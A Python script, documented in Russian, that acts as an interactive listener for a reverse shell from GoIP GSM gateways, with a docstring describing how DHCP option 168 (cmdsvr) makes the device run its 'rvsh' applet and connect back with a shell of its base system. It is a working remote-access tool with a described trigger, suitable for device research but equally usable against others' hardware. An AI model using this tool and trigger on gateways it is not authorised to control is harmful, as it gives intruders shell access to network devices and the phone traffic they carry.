#!/usr/bin/env python3
"""Интерактивный приёмник reverse shell от GoIP (апплет rvsh).

GoIP, получив DHCP-опцию cmdsvr (код 168) = "<ваш_ip>:<port>", выполняет
`rvsh <ip:port>` и отдаёт сюда интерактивный shell вендорского sh
(stdin/stdout = сокет), в контексте базовой системы fs1 (есть /bin/update,
/sbin/up, busybox). Этот скрипт даёт ЖИВОЙ shell: вводите команды — видите вывод.

Запускать в СВОЁМ терминале (живой TTY), не в фоне:
  python3 rvsh_shell.py 17000                 # ждать и дать интерактивный shell
  python3 rvsh_shell.py 17000 --loop          # после разрыва снова ждать подключение
  python3 rvsh_shell.py 17000 --cmd "cat /etc/VERSION"   # сначала авто-команда, потом интерактив

Выход: Ctrl-D (закрыть ввод) или Ctrl-C. Порт высокий => root не нужен.
Построчный режим (терминал в обычном cooked-режиме): печатаете строку, Enter — она уходит.
"""
import sys, socket, select, os, argparse


def session(conn, peer, pre_cmd=None):
    sys.stderr.write("\r\n*** reverse shell от %s:%d — вводите команды, Ctrl-D для выхода ***\r\n" % peer)
    sys.stderr.flush()
    try:
        conn.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    except OSError:
        pass
    conn.sendall(b"\n")                       # разбудить/получить приглашение
    if pre_cmd:
        conn.sendall(pre_cmd.encode() + b"\n")
    stdin_fd = sys.stdin.fileno()
    while True:
        try:
            r, _, _ = select.select([conn, stdin_fd], [], [])
        except (InterruptedError, OSError):
            break
        if conn in r:
            try:
                data = conn.recv(4096)
            except OSError:
                break
            if not data:
                sys.stderr.write("\r\n*** соединение закрыто (устройство вышло/ребут) ***\r\n")
                break
            os.write(sys.stdout.fileno(), data)
        if stdin_fd in r:
            line = os.read(stdin_fd, 4096)
            if not line:                       # Ctrl-D — закрываем свою сторону
                try:
                    conn.shutdown(socket.SHUT_WR)
                except OSError:
                    pass
            else:
                try:
                    conn.sendall(line)
                except OSError:
                    break


def main():
    ap = argparse.ArgumentParser(description="Интерактивный приёмник reverse shell (rvsh) от GoIP")
    ap.add_argument("port", type=int)
    ap.add_argument("--host", default="0.0.0.0", help="адрес прослушивания (по умолчанию все)")
    ap.add_argument("--cmd", default=None, help="команда, отправляемая сразу после подключения")
    ap.add_argument("--loop", action="store_true", help="после разрыва снова ждать подключение")
    a = ap.parse_args()

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((a.host, a.port))
    srv.listen(1)
    while True:
        sys.stderr.write("Жду reverse shell на %s:%d ...\n" % (a.host, a.port))
        sys.stderr.flush()
        conn, peer = srv.accept()
        try:
            session(conn, peer, a.cmd)
        finally:
            try:
                conn.close()
            except OSError:
                pass
        if not a.loop:
            break
    srv.close()


if __name__ == "__main__":
    main()
